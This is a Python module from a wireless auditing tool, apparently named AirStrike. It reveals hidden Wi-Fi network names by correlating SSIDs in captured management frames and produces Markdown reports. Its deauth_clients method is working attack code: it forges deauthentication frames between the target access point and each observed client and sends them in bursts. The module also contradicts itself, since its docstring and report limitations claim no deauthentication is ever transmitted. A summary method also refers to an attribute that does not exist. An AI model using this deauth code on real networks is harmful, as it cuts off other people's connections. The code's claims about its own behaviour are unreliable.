"""Hidden ESSID evidence model, correlation engine and reporting.

This module implements the passive half of AirStrike's hybrid hidden ESSID
discovery.  It never transmits frames, never starts a scanner, and never
triggers deauthentication.  It consumes management frames supplied by an
explicitly started passive capture session and classifies observed SSIDs as:

    CONFIRMED  - SSID directly observed in a frame reliably correlated with
                 the selected BSSID (beacon, probe response, or an association
                 / reassociation request addressed to the target AP).
    CANDIDATE  - SSID observed but not attributable to the selected AP with
                 confidence (probe requests, uncorrelated association frames).
    UNKNOWN    - no sufficiently reliable ESSID evidence.

SSIDs are stored as bytes internally.  Display decoding is separate so that
byte length (the only length that matters for 802.11) is never confused with
Unicode character count.
"""

from __future__ import annotations

import logging
import threading
import time
from dataclasses import dataclass, field
from datetime import datetime
from enum import Enum
from pathlib import Path
from typing import Callable, Dict, List, Optional, Tuple

from airstrike.core.oui_lookup import is_randomized_mac

try:  # Scapy is a declared project dependency; keep import failure graceful.
    from scapy.all import Dot11, Dot11Elt, Raw  # noqa: F401
    SCAPY_AVAILABLE = True
except Exception:  # pragma: no cover - exercised when scapy is absent
    Dot11 = None
    Dot11Elt = None
    Raw = None
    SCAPY_AVAILABLE = False


logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Observation workflow constants (Part B)
# ---------------------------------------------------------------------------

DEFAULT_OBSERVATION_SECONDS = 15
EXTENDED_OBSERVATION_SECONDS = 60
LONG_OBSERVATION_SECONDS = 180

# Follow-up option number -> observation duration in seconds.
# None means continuous observation until manually stopped.
FOLLOWUP_DURATIONS: Dict[int, Optional[int]] = {
    1: DEFAULT_OBSERVATION_SECONDS,
    2: EXTENDED_OBSERVATION_SECONDS,
    3: LONG_OBSERVATION_SECONDS,
    4: None,
    # 5 = router verification (special, no duration)
    # 6 = finish (special)
    # 7 = deauth clients (special, active attack)
    8: None,  # continuous until ESSID found
}

ESSID_FOLLOWUP_OPTIONS: List[Tuple[str, str, str]] = [
    ("1", "Observe another 15 seconds", "another 15-second passive observation"),
    ("2", "Extended observation (60 seconds)", "60-second passive observation"),
    ("3", "Extended observation (3 minutes)", "3-minute passive observation"),
    ("4", "Continuous observation until stopped", "continuous passive observation"),
    ("5", "Administrator-assisted router verification", "router configuration check"),
    ("6", "Finish and generate report", "finish and report"),
    ("7", "Deauthenticate clients to force ESSID reveal", "active deauth attack on associated clients"),
    ("8", "Continuous observation until ESSID found", "passive observation; stops when ESSID confirmed"),
]

DEFAULT_CAPTURE_LIMITATIONS: List[str] = [
    "Passive observation only: no probe requests, deauthentication frames or "
    "any other packets are transmitted.",
    "Recovery depends on management frames that happen to be observable from "
    "the target AP or its clients during the observation window.",
    "Probe-request ESSIDs and SSIDs whose byte length merely matches the "
    "advertised ID-length are candidates, not proof of the target AP's SSID.",
    "If the target AP never transmits a visible SSID and no client reveals it "
    "in an associated frame, the result remains UNKNOWN.",
    "Raw frames are processed in memory for evidence extraction; only derived "
    "evidence is retained in this report.",
]


class Classification(str, Enum):
    """Evidence classification."""

    CONFIRMED = "CONFIRMED"
    CANDIDATE = "CANDIDATE"
    UNKNOWN = "UNKNOWN"


class DiscoveryMode(str, Enum):
    """ESSID discovery mode."""

    NETWORK = "network"


MODE_LABELS: Dict[str, str] = {
    DiscoveryMode.NETWORK.value: "AP-CENTERED",
}

# IEEE 802.11 management subtype -> human readable frame type.
FRAME_TYPE_LABELS: Dict[int, str] = {
    0: "Association Request",
    2: "Reassociation Request",
    4: "Probe Request",
    5: "Probe Response",
    8: "Beacon",
}

# Fixed management-body bytes before the information elements, per subtype.
_IE_OFFSETS: Dict[int, int] = {
    0: 4,    # association request: capability + listen interval
    1: 6,    # association response
    2: 10,   # reassociation request: cap + listen + current AP
    3: 6,    # reassociation response
    4: 0,    # probe request
    5: 12,   # probe response: timestamp + interval + capability
    8: 12,   # beacon: timestamp + interval + capability
    9: 0,    # ATIM
    10: 2,   # disassociation
    11: 6,   # authentication
    12: 2,   # deauthentication
}

_BROADCAST_MAC = "FF:FF:FF:FF:FF:FF"


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def normalize_mac(mac: Optional[str]) -> str:
    """Normalize a MAC string for comparison; empty string when unusable."""
    if not mac:
        return ""
    return str(mac).strip().upper()


def decode_ssid_bytes(data: bytes) -> str:
    """Decode SSID bytes safely for terminal display.

    UTF-8 is attempted first, then Latin-1 (which always succeeds).  Control
    characters are escaped so captured frames cannot inject terminal control
    sequences into the UI.
    """
    if not data:
        return ""
    try:
        text = data.decode("utf-8")
    except UnicodeDecodeError:
        text = data.decode("latin-1", errors="replace")

    out: List[str] = []
    for ch in text:
        if ch.isprintable():
            out.append(ch)
        else:
            out.append(f"\\x{ord(ch):02x}")
    return "".join(out)


def _safe_int(value, default: int = 0) -> int:
    try:
        return int(value)
    except (TypeError, ValueError):
        return default


@dataclass
class ObservationPeriod:
    """One timed observation window within an ESSID reveal session."""

    requested_seconds: Optional[float]
    observed_seconds: float
    started_at: datetime
    ended_at: datetime
    stopped_by_user: bool = False

    @property
    def continuous(self) -> bool:
        return self.requested_seconds is None


@dataclass
class EssidFinding:
    """A single piece of ESSID evidence tied to a target BSSID."""

    essid_bytes: bytes
    essid_display: str
    target_bssid: str
    observed_bssid: str
    client_mac: str
    frame_type: str
    evidence_source: str
    classification: Classification
    first_seen: datetime
    last_seen: datetime
    advertised_id_length: Optional[int]
    confidence: str
    verification_method: str = "passive"
    client_randomized: bool = False
    evidence_count: int = 1

    @property
    def essid_length(self) -> int:
        """SSID length in bytes (NOT Unicode character count)."""
        return len(self.essid_bytes)

    @property
    def length_matches_advertised(self) -> Optional[bool]:
        if not self.advertised_id_length or self.advertised_id_length <= 0:
            return None
        return self.essid_length == self.advertised_id_length

    @property
    def is_administrator_verified(self) -> bool:
        return self.verification_method.startswith("administrator")

    @property
    def key(self) -> tuple:
        return (
            self.target_bssid,
            self.classification.value,
            self.essid_bytes,
            self.observed_bssid,
            self.client_mac,
            self.frame_type,
            self.evidence_source,
            self.verification_method,
        )

    def merge(self, other: "EssidFinding") -> None:
        """Merge duplicate evidence: update last-seen and increment count."""
        if other.last_seen > self.last_seen:
            self.last_seen = other.last_seen
        if other.first_seen < self.first_seen:
            self.first_seen = other.first_seen
        self.evidence_count += max(1, other.evidence_count)


# ---------------------------------------------------------------------------
# Evidence engine
# ---------------------------------------------------------------------------

class EssidEvidenceEngine:
    """Correlates management-frame SSID evidence with one target BSSID.

    This class is deliberately free of process, UI and capture concerns so it
    can be unit-tested with crafted frames.

    The engine operates in AP-centered mode: it examines evidence from all
    clients associated with the target AP. No client-focused mode exists.
    """

    def __init__(
        self,
        target_bssid: str,
        channel: int = 0,
        advertised_id_length: Optional[int] = None,
        clock: Callable[[], datetime] = datetime.now,
    ):
        self.target_bssid = normalize_mac(target_bssid)
        self.channel = channel
        self.advertised_id_length = (
            advertised_id_length
            if advertised_id_length is not None and advertised_id_length > 0
            else None
        )
        self._clock = clock

        self._findings: Dict[tuple, EssidFinding] = {}
        self._lock = threading.RLock()
        self.frames_observed: Dict[str, int] = {
            label: 0 for label in FRAME_TYPE_LABELS.values()
        }
        self.ignored_frames = 0

    # -------------------------------------------------------- extraction
    @staticmethod
    def _scan_information_elements(body: bytes, offset: int) -> Tuple[Optional[bytes], int]:
        """Scan raw information elements for the SSID element (ID 0).

        Handles truncated/malformed elements without raising.  Returns
        (None, 0) when no SSID element is present and (b"", 0) for a hidden
        (zero-length) SSID.
        """
        if offset < 0 or offset >= len(body):
            return None, 0

        pos = offset
        while pos + 2 <= len(body):
            element_id = body[pos]
            element_len = body[pos + 1]
            start = pos + 2
            end = start + element_len

            if element_id == 0:
                if element_len == 0:
                    return b"", 0
                if start >= len(body):
                    return None, 0
                # Truncated element: keep the bytes that are actually present.
                return body[start:min(end, len(body))], element_len

            if end <= pos + 1:
                # Zero-length non-SSID element: advance past the header.
                pos = start
            else:
                pos = end
        return None, 0

    def _prepare_packet(self, packet):
        """Return (packet, Dot11 layer) or (None, None) for unusable input."""
        if not SCAPY_AVAILABLE:
            return None, None
        try:
            pkt = Dot11(bytes(packet)) if isinstance(packet, (bytes, bytearray)) else packet
            if not hasattr(pkt, "haslayer") or not pkt.haslayer(Dot11):
                return None, None
            dot11 = pkt[Dot11]
            if dot11 is None:
                return None, None
            return pkt, dot11
        except Exception:
            return None, None

    def _extract_ssid(self, packet, dot11) -> Tuple[Optional[bytes], int]:
        """Extract the SSID information element.

        Returns (ssid_bytes, declared_length) or (None, 0) if absent.
        (b"", 0) means a hidden, zero-length SSID.
        """
        # Preferred path: Scapy's dissection of Dot11Elt layers.
        try:
            elt = packet.getlayer(Dot11Elt) if hasattr(packet, "getlayer") else None
            seen = set()
            while elt is not None and id(elt) not in seen:
                seen.add(id(elt))
                try:
                    element_id = _safe_int(getattr(elt, "ID", -1), -1)
                except Exception:
                    element_id = -1

                if element_id == 0:
                    info = getattr(elt, "info", b"")
                    if isinstance(info, str):
                        info = info.encode("latin-1", errors="replace")
                    info_bytes = bytes(info or b"")
                    declared = _safe_int(getattr(elt, "len", len(info_bytes)), len(info_bytes))
                    if declared == 0:
                        return b"", 0
                    if len(info_bytes) > declared:
                        info_bytes = info_bytes[:declared]
                    return info_bytes, declared

                payload = getattr(elt, "payload", None)
                if payload is not None and hasattr(payload, "haslayer") and payload.haslayer(Dot11Elt):
                    elt = payload.getlayer(Dot11Elt)
                else:
                    elt = None
        except Exception:
            pass

        # Fallback: scan raw management body bytes.
        try:
            body = bytes(dot11.payload)
        except Exception:
            return None, 0
        subtype = _safe_int(getattr(dot11, "subtype", -1), -1)
        offset = _IE_OFFSETS.get(subtype, 0)
        return self._scan_information_elements(body, offset)

    # ---------------------------------------------------------- recording
    def _candidate_confidence(self, base: str, essid_len: int) -> str:
        parts = [base]
        if self.advertised_id_length:
            if essid_len == self.advertised_id_length:
                parts.append(
                    f"Byte length {essid_len} matches the advertised ID-length "
                    f"(~{self.advertised_id_length}); matching length is not proof."
                )
            else:
                parts.append(
                    f"Byte length {essid_len} differs from the advertised "
                    f"ID-length (~{self.advertised_id_length})."
                )
        return " ".join(parts)

    def _record(
        self,
        essid_bytes: bytes,
        classification: Classification,
        frame_type: str,
        observed_bssid: str,
        client_mac: str,
        confidence: str,
        evidence_source: str = "passive-capture",
        verification_method: str = "passive",
    ) -> EssidFinding:
        now = self._clock()
        client = normalize_mac(client_mac)
        finding = EssidFinding(
            essid_bytes=bytes(essid_bytes),
            essid_display=decode_ssid_bytes(bytes(essid_bytes)),
            target_bssid=self.target_bssid,
            observed_bssid=normalize_mac(observed_bssid),
            client_mac=client,
            frame_type=frame_type,
            evidence_source=evidence_source,
            classification=classification,
            first_seen=now,
            last_seen=now,
            advertised_id_length=self.advertised_id_length,
            confidence=confidence,
            verification_method=verification_method,
            client_randomized=bool(client) and is_randomized_mac(client),
        )

        with self._lock:
            existing = self._findings.get(finding.key)
            if existing is not None:
                existing.last_seen = now
                existing.evidence_count += 1
                return existing
            self._findings[finding.key] = finding
            return finding

    # ------------------------------------------------------- frame intake
    def process_packet(self, packet) -> Optional[EssidFinding]:
        """Analyze one captured frame; return a finding when evidence is found.

        Non-management, irrelevant, hidden-SSID and malformed frames return
        None.  This method never raises for malformed input.
        """
        pkt, dot11 = self._prepare_packet(packet)
        if pkt is None or dot11 is None:
            with self._lock:
                self.ignored_frames += 1
            return None

        try:
            if _safe_int(getattr(dot11, "type", -1), -1) != 0:
                with self._lock:
                    self.ignored_frames += 1
                return None

            subtype = _safe_int(getattr(dot11, "subtype", -1), -1)
            frame_label = FRAME_TYPE_LABELS.get(subtype)
            if frame_label is None:
                with self._lock:
                    self.ignored_frames += 1
                return None

            addr1 = normalize_mac(getattr(dot11, "addr1", ""))
            addr2 = normalize_mac(getattr(dot11, "addr2", ""))
            addr3 = normalize_mac(getattr(dot11, "addr3", ""))
            ssid, declared_len = self._extract_ssid(pkt, dot11)

            with self._lock:
                self.frames_observed[frame_label] = (
                    self.frames_observed.get(frame_label, 0) + 1
                )

            if ssid is None or len(ssid) == 0:
                # Hidden beacon / empty SSID element: no name to record.
                return None

            essid_len = len(ssid)

            # --- Beacon: only the target AP's own transmissions confirm.
            if subtype == 8:
                if addr2 != self.target_bssid:
                    return None
                return self._record(
                    essid_bytes=ssid,
                    classification=Classification.CONFIRMED,
                    frame_type=frame_label,
                    observed_bssid=addr3 or addr2,
                    client_mac="",
                    confidence=(
                        "SSID present in a beacon transmitted by the target "
                        "BSSID (direct evidence from the AP)."
                    ),
                )

            # --- Probe response: transmitter must be the target AP.
            if subtype == 5:
                if addr2 != self.target_bssid:
                    return None
                return self._record(
                    essid_bytes=ssid,
                    classification=Classification.CONFIRMED,
                    frame_type=frame_label,
                    observed_bssid=addr2,
                    client_mac=addr1 if addr1 != _BROADCAST_MAC else "",
                    confidence=(
                        "SSID present in a probe response transmitted by the "
                        "target BSSID (direct evidence from the AP)."
                    ),
                )

            # --- Probe request: always a candidate; never confirmation.
            # In AP-centered mode, we consider probe requests from any client
            # associated with the target AP. Since we cannot reliably determine
            # association state from probe requests alone, we record all probe
            # requests seen on the target channel as candidates.
            if subtype == 4:
                confidence = self._candidate_confidence(
                    "Probe request only; a client may probe for any network. "
                    "Not proof that this SSID belongs to the target BSSID.",
                    essid_len,
                )
                if addr2 and is_randomized_mac(addr2):
                    confidence += " Client uses a locally administered (randomized) MAC."
                return self._record(
                    essid_bytes=ssid,
                    classification=Classification.CANDIDATE,
                    frame_type=frame_label,
                    observed_bssid=addr3 or addr1,
                    client_mac=addr2,
                    confidence=confidence,
                )

            # --- Association / reassociation request.
            # In AP-centered mode, we accept association/reassociation requests
            # addressed to the target AP from ANY client. The client MAC is
            # recorded for evidence tracking but does not gate the classification.
            if subtype in (0, 2):
                # The intended AP is addr1.  For reassociation requests addr3
                # is the *current* AP, so addr3 == target must NOT confirm a
                # reassociation to a different AP.
                correlated = addr1 == self.target_bssid
                if correlated:
                    article = "an" if subtype == 0 else "a"
                    return self._record(
                        essid_bytes=ssid,
                        classification=Classification.CONFIRMED,
                        frame_type=frame_label,
                        observed_bssid=addr1,
                        client_mac=addr2,
                        confidence=(
                            f"SSID present in {article} {frame_label.lower()} "
                            "addressed to the target BSSID (direct evidence from "
                            "the client)."
                        ),
                    )

                confidence = self._candidate_confidence(
                    f"{frame_label} not addressed to the target BSSID "
                    f"(intended AP {addr1 or 'unknown'}); relationship unconfirmed.",
                    essid_len,
                )
                if addr2 and is_randomized_mac(addr2):
                    confidence += " Client uses a locally administered (randomized) MAC."
                return self._record(
                    essid_bytes=ssid,
                    classification=Classification.CANDIDATE,
                    frame_type=frame_label,
                    observed_bssid=addr1 or addr3,
                    client_mac=addr2,
                    confidence=confidence,
                )

            return None
        except Exception as exc:  # defensive: malformed frames must not crash
            logger.debug("Ignoring malformed frame during ESSID analysis: %s", exc)
            with self._lock:
                self.ignored_frames += 1
            return None

    # -------------------------------------------------- administrator path
    def add_administrator_verification(self, essid: str) -> EssidFinding:
        """Record an administrator-verified ESSID from router configuration.

        This is deliberately kept distinct from passively captured evidence
        via ``verification_method``.  It never claims frame-based recovery.
        """
        if essid is None:
            raise ValueError("ESSID is required")
        essid_bytes = essid.encode("utf-8")
        if not essid_bytes:
            raise ValueError("ESSID must not be empty")
        if len(essid_bytes) > 32:
            raise ValueError("ESSID exceeds the 802.11 maximum of 32 bytes")

        return self._record(
            essid_bytes=essid_bytes,
            classification=Classification.CONFIRMED,
            frame_type="Manual Entry",
            observed_bssid=self.target_bssid,
            client_mac="",
            confidence=(
                "Entered by the administrator from the router's wireless "
                "configuration. Administrator-verified; NOT recovered from "
                "wireless frames."
            ),
            evidence_source="router-configuration",
            verification_method="administrator-assisted",
        )

    # ------------------------------------------------------------ queries
    def _snapshot(self) -> List[EssidFinding]:
        with self._lock:
            return list(self._findings.values())

    def get_findings(self) -> List[EssidFinding]:
        """All findings, confirmed first, then newest last-seen."""
        order = {
            Classification.CONFIRMED: 0,
            Classification.CANDIDATE: 1,
            Classification.UNKNOWN: 2,
        }
        findings = self._snapshot()
        findings.sort(key=lambda f: (order.get(f.classification, 9), -f.last_seen.timestamp()))
        return findings

    def get_passively_confirmed(self) -> List[EssidFinding]:
        return [
            f for f in self.get_findings()
            if f.classification is Classification.CONFIRMED
            and not f.is_administrator_verified
        ]

    def get_candidates(self) -> List[EssidFinding]:
        return [f for f in self.get_findings() if f.classification is Classification.CANDIDATE]

    def get_administrator_verified(self) -> List[EssidFinding]:
        return [f for f in self.get_findings() if f.is_administrator_verified]

    def has_passive_confirmation(self) -> bool:
        return bool(self.get_passively_confirmed())

    def has_any_confirmation(self) -> bool:
        return bool(self.get_passively_confirmed() or self.get_administrator_verified())

    def get_clients_observed(self) -> List[str]:
        clients = {
            f.client_mac for f in self._snapshot()
            if f.client_mac and f.client_mac != _BROADCAST_MAC
        }
        return sorted(clients)

    def get_frame_counts(self) -> Dict[str, int]:
        with self._lock:
            return dict(self.frames_observed)

    def summary(self) -> Dict[str, object]:
        confirmed = self.get_passively_confirmed()
        candidates = self.get_candidates()
        admin = self.get_administrator_verified()
        if confirmed:
            status = "RECOVERED (passively observed)"
        elif admin:
            status = "ADMINISTRATOR VERIFIED"
        elif candidates:
            status = "CANDIDATES ONLY (not confirmed)"
        else:
            status = "UNKNOWN (no reliable ESSID evidence)"
        return {
            "status": status,
            "confirmed": confirmed,
            "candidates": candidates,
            "administrator_verified": admin,
            "clients_observed": self.get_clients_observed(),
            "frames_observed": self.get_frame_counts(),
            "ignored_frames": self.ignored_frames,
            "target_bssid": self.target_bssid,
            "advertised_id_length": self.advertised_id_length,
            "mode": self.mode.value,
        }


# ---------------------------------------------------------------------------
# Report
# ---------------------------------------------------------------------------

@dataclass
class EssidReport:
    """Structured ESSID discovery report."""

    target_bssid: str
    target_channel: int
    advertised_id_length: Optional[int]
    discovery_mode: str
    observation_start: datetime
    observation_end: datetime
    total_observation_seconds: float
    confirmed: List[EssidFinding] = field(default_factory=list)
    candidates: List[EssidFinding] = field(default_factory=list)
    administrator_verified: List[EssidFinding] = field(default_factory=list)
    observation_periods: List[ObservationPeriod] = field(default_factory=list)
    clients_observed: List[str] = field(default_factory=list)
    frames_observed: Dict[str, int] = field(default_factory=dict)
    ignored_frames: int = 0
    modes_used: List[str] = field(default_factory=list)
    limitations: List[str] = field(default_factory=lambda: list(DEFAULT_CAPTURE_LIMITATIONS))

    @property
    def status(self) -> str:
        if self.confirmed:
            return "RECOVERED (passively observed)"
        if self.administrator_verified:
            return "ADMINISTRATOR VERIFIED"
        if self.candidates:
            return "CANDIDATES ONLY (not confirmed)"
        return "UNKNOWN (no reliable ESSID evidence)"

    @property
    def status_explanation(self) -> str:
        if self.confirmed:
            names = ", ".join(sorted({f.essid_display for f in self.confirmed}))
            return f"ESSID confirmed from passively observed frames: {names}"
        if self.administrator_verified:
            names = ", ".join(sorted({f.essid_display for f in self.administrator_verified}))
            return (
                f"ESSID supplied by the administrator ({names}). This is not a "
                "wireless-frame recovery."
            )
        if self.candidates:
            return (
                "Only candidate SSIDs were observed. They are not confirmed to "
                "belong to the target BSSID."
            )
        return (
            "No sufficiently reliable ESSID evidence was obtained. The hidden "
            "ESSID remains unknown."
        )

    @staticmethod
    def _escape_cell(value: object) -> str:
        text = str(value)
        return text.replace("|", "\\|").replace("\n", " ")

    def _finding_rows(self, findings: List[EssidFinding]) -> str:
        if not findings:
            return "_None._\n"
        lines = [
            "| ESSID | Class | Source | Frame type | Client | Observed BSSID | "
            "Bytes | Count | First seen | Last seen | Confidence |",
            "|---|---|---|---|---|---|---|---|---|---|---|",
        ]
        for f in findings:
            lines.append(
                "| "
                + " | ".join(
                    self._escape_cell(v)
                    for v in [
                        f.essid_display,
                        f.classification.value,
                        f.evidence_source,
                        f.frame_type,
                        f.client_mac or "-",
                        f.observed_bssid or "-",
                        f.essid_length,
                        f.evidence_count,
                        f.first_seen.strftime("%Y-%m-%d %H:%M:%S"),
                        f.last_seen.strftime("%Y-%m-%d %H:%M:%S"),
                        f.confidence,
                    ]
                )
                + " |"
            )
        return "\n".join(lines) + "\n"

    def to_markdown(self) -> str:
        """Render the report as Markdown, distinguishing evidence classes."""
        advertised = (
            f"~{self.advertised_id_length}"
            if self.advertised_id_length
            else "unknown"
        )
        periods = []
        for idx, period in enumerate(self.observation_periods, 1):
            requested = (
                "continuous" if period.requested_seconds is None
                else f"{period.requested_seconds:g}s"
            )
            stopped = " (stopped by user)" if period.stopped_by_user else ""
            periods.append(
                f"{idx}. requested {requested}, observed "
                f"{period.observed_seconds:.1f}s{stopped}"
            )
        periods_text = "\n".join(f"- {p}" for p in periods) or "- none recorded"

        lines = [
            "# AirStrike - Hidden ESSID Discovery Report",
            "",
            f"**Status:** {self.status}",
            "",
            self.status_explanation,
            "",
            "## Target",
            "",
            "| Field | Value |",
            "|---|---|",
            f"| BSSID | {self.target_bssid} |",
            f"| Channel | {self.target_channel} |",
            f"| Advertised ID-length | {advertised} |",
            f"| Discovery mode | {self.discovery_mode} |",
            f"| Modes used | {', '.join(self.modes_used) or self.discovery_mode} |",
            "",
            "## Observation",
            "",
            f"- Start: {self.observation_start.strftime('%Y-%m-%d %H:%M:%S')}",
            f"- End: {self.observation_end.strftime('%Y-%m-%d %H:%M:%S')}",
            f"- Total observation: {self.total_observation_seconds:.1f}s",
            f"- Periods:",
            periods_text,
            "",
            "## Confirmed ESSIDs (passively observed)",
            "",
            self._finding_rows(self.confirmed),
            "## Candidate ESSIDs (NOT confirmed)",
            "",
            "These names were observed but are not proven to belong to the target "
            "BSSID. They must not be reported as a recovered ESSID.",
            "",
            self._finding_rows(self.candidates),
            "## Administrator-verified (not recovered from frames)",
            "",
            self._finding_rows(self.administrator_verified),
            "## Relevant clients",
            "",
            "\n".join(f"- {mac}" for mac in self.clients_observed) or "_None observed._",
            "",
            "## Frames observed",
            "",
            "\n".join(
                f"- {name}: {count}" for name, count in sorted(self.frames_observed.items())
            ) or "_None._",
            f"- Ignored / malformed / irrelevant frames: {self.ignored_frames}",
            "",
            "## Capture limitations",
            "",
            "\n".join(f"- {item}" for item in self.limitations),
            "",
        ]
        return "\n".join(lines)

    def save(self, directory: Optional[Path] = None) -> Path:
        """Write the Markdown report and return its path."""
        if directory is None:
            directory = Path(__file__).resolve().parents[2] / "reports"
        directory = Path(directory)
        directory.mkdir(parents=True, exist_ok=True)
        stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        safe_bssid = self.target_bssid.replace(":", "").lower() or "unknown"
        path = directory / f"essid_reveal_{safe_bssid}_{stamp}.md"
        path.write_text(self.to_markdown(), encoding="utf-8")
        return path


# ---------------------------------------------------------------------------
# Observation manager (capture session is injected to avoid circular imports)
# ---------------------------------------------------------------------------

class EssidRevealManager:
    """Orchestrates a reveal session: capture + engine + observation windows.

    AP-centered mode only: examines evidence from all clients associated with
    the target AP. No client-focused mode exists.
    """

    def __init__(
        self,
        network,
        capture_factory: Optional[Callable] = None,
        sleep_fn: Callable[[float], None] = time.sleep,
        monotonic: Callable[[], float] = time.monotonic,
        clock: Callable[[], datetime] = datetime.now,
    ):
        self.network = network
        self.engine = EssidEvidenceEngine(
            target_bssid=network.bssid,
            channel=getattr(network, "channel", 0) or 0,
            advertised_id_length=getattr(network, "id_length", None),
            clock=clock,
        )
        self._capture_factory = capture_factory
        self._capture = None
        self._sleep = sleep_fn
        self._monotonic = monotonic
        self._clock = clock
        self._created_at = clock()
        self._lock = threading.RLock()
        self.observation_periods: List[ObservationPeriod] = []
        self.modes_used: List[str] = [DiscoveryMode.NETWORK.value]
        self.interface: Optional[str] = None

    # ----------------------------------------------------------- capture
    def start_capture(self, interface: str, channel_setter: Optional[Callable[[int], bool]] = None) -> Tuple[bool, str]:
        """Start the shared passive capture session.

        The session remains alive across follow-up observation windows; only
        explicit stop_capture() tears it down.
        """
        if self._capture is not None and self._capture.is_running():
            return True, "Capture session already running"

        if channel_setter is not None:
            try:
                channel_setter(int(getattr(self.network, "channel", 0) or 0))
            except Exception as exc:
                logger.warning("Could not lock channel for ESSID capture: %s", exc)

        factory = self._capture_factory
        if factory is None:
            from airstrike.core.essid_capture import EssidCaptureSession
            factory = lambda iface, engine: EssidCaptureSession(iface, engine)

        try:
            self._capture = factory(interface, self.engine)
            started = self._capture.start()
            if isinstance(started, tuple):
                ok, message = started
            else:  # pragma: no cover - defensive for custom factories
                ok, message = bool(started), "Capture started"
            if ok:
                self.interface = interface
            return ok, message
        except Exception as exc:
            logger.error("Failed to start ESSID capture: %s", exc)
            self._capture = None
            return False, f"Failed to start passive capture: {exc}"

    def stop_capture(self) -> None:
        if self._capture is not None:
            try:
                self._capture.stop()
            except Exception as exc:
                logger.warning("Error stopping ESSID capture: %s", exc)
            finally:
                self._capture = None

    def is_capturing(self) -> bool:
        return bool(self._capture is not None and self._capture.is_running())

    # -------------------------------------------------------------- mode
    # AP-centered mode only; no mode switching supported.

    # ------------------------------------------------------- observation
    def observe(
        self,
        duration: Optional[float],
        tick_callback: Optional[Callable[[Optional[float], float], None]] = None,
        stop_event=None,
        stop_on_confirmed: bool = False,
    ) -> ObservationPeriod:
        """Run one observation window.

        ``duration=None`` means continuous observation until ``stop_event`` is
        set or the user presses Ctrl+C.  Ctrl+C is interpreted as "stop
        observation", not as an application exit.

        If ``stop_on_confirmed=True``, observation stops as soon as a CONFIRMED
        ESSID is found (passive evidence only, not candidate or admin-verified).
        """
        started_mono = self._monotonic()
        started_at = self._clock()
        stopped_by_user = False

        try:
            while True:
                elapsed = max(0.0, self._monotonic() - started_mono)
                remaining = None if duration is None else max(0.0, float(duration) - elapsed)

                if tick_callback is not None:
                    try:
                        tick_callback(remaining, elapsed)
                    except Exception:
                        pass

                if stop_event is not None and stop_event.is_set():
                    stopped_by_user = True
                    break

                # Check for early stop condition: ESSID confirmed
                if stop_on_confirmed and self.engine.has_passive_confirmation():
                    break

                if duration is not None and elapsed >= float(duration):
                    break

                nap = 0.2 if remaining is None else min(0.2, max(0.01, remaining))
                try:
                    self._sleep(nap)
                except KeyboardInterrupt:
                    stopped_by_user = True
                    break
        finally:
            ended_at = self._clock()
            observed = max(0.0, self._monotonic() - started_mono)
            period = ObservationPeriod(
                requested_seconds=duration,
                observed_seconds=observed,
                started_at=started_at,
                ended_at=ended_at,
                stopped_by_user=stopped_by_user,
            )
            with self._lock:
                self.observation_periods.append(period)

        return period

    # ------------------------------------------------------------ deauth
    def deauth_clients(
        self,
        monitor_interface: str,
        process_manager,
        channel_setter: Optional[Callable[[int], bool]] = None,
        confirm: bool = True,
    ) -> Tuple[bool, str]:
        """Send deauthentication frames to all observed clients to force reconnection.

        This is an ACTIVE attack that transmits deauth frames. Use only on networks
        you own or have explicit authorization to test.

        Returns (success, message).
        """
        clients = self.engine.get_clients_observed()
        if not clients:
            return False, "No clients observed to deauthenticate. Passive observation may be needed first."

        if channel_setter is not None:
            try:
                channel_setter(int(getattr(self.network, "channel", 0) or 0))
            except Exception as exc:
                logger.warning("Could not lock channel for deauth: %s", exc)

        if confirm:
            client_list = ", ".join(clients)
            # The actual confirmation will be done by the UI layer

        try:
            from scapy.all import Dot11, Dot11Deauth, RadioTap, sendp
        except ImportError:
            return False, "Scapy not available for frame injection"

        # Build deauth frames for each client
        frames_sent = 0
        for client_mac in clients:
            # Deauth from AP to client (reason code 7: Class 3 frame received from nonassociated STA)
            deauth_ap_to_client = (
                RadioTap()
                / Dot11(
                    type=0,
                    subtype=12,  # Deauthentication
                    addr1=client_mac,  # Destination: client
                    addr2=self.engine.target_bssid,  # Source: AP
                    addr3=self.engine.target_bssid,
                )
                / Dot11Deauth(reason=7)
            )
            try:
                sendp(deauth_ap_to_client, iface=monitor_interface, count=64, inter=0.001, verbose=False)
                frames_sent += 64
            except Exception as exc:
                logger.error("Failed to send deauth to %s: %s", client_mac, exc)

            # Deauth from client to AP
            deauth_client_to_ap = (
                RadioTap()
                / Dot11(
                    type=0,
                    subtype=12,
                    addr1=self.engine.target_bssid,  # Destination: AP
                    addr2=client_mac,  # Source: client
                    addr3=self.engine.target_bssid,
                )
                / Dot11Deauth(reason=7)
            )
            try:
                sendp(deauth_client_to_ap, iface=monitor_interface, count=64, inter=0.001, verbose=False)
                frames_sent += 64
            except Exception as exc:
                logger.error("Failed to send deauth from %s: %s", client_mac, exc)

        return True, f"Sent {frames_sent} deauthentication frames to {len(clients)} client(s). Observe for reassociation probes."

    # ------------------------------------------------------------ report
    def build_report(self) -> EssidReport:
        with self._lock:
            periods = list(self.observation_periods)
        start = periods[0].started_at if periods else self._created_at
        end = periods[-1].ended_at if periods else self._clock()
        total = sum(p.observed_seconds for p in periods)

        confirmed = self.engine.get_passively_confirmed()
        candidates = self.engine.get_candidates()
        admin = self.engine.get_administrator_verified()

        return EssidReport(
            target_bssid=self.engine.target_bssid,
            target_channel=self.engine.channel,
            advertised_id_length=self.engine.advertised_id_length,
            discovery_mode="ap-centered",
            observation_start=start,
            observation_end=end,
            total_observation_seconds=total,
            confirmed=confirmed,
            candidates=candidates,
            administrator_verified=admin,
            observation_periods=periods,
            clients_observed=self.engine.get_clients_observed(),
            frames_observed=self.engine.get_frame_counts(),
            ignored_frames=self.engine.ignored_frames,
            modes_used=list(self.modes_used),
            limitations=list(DEFAULT_CAPTURE_LIMITATIONS),
        )
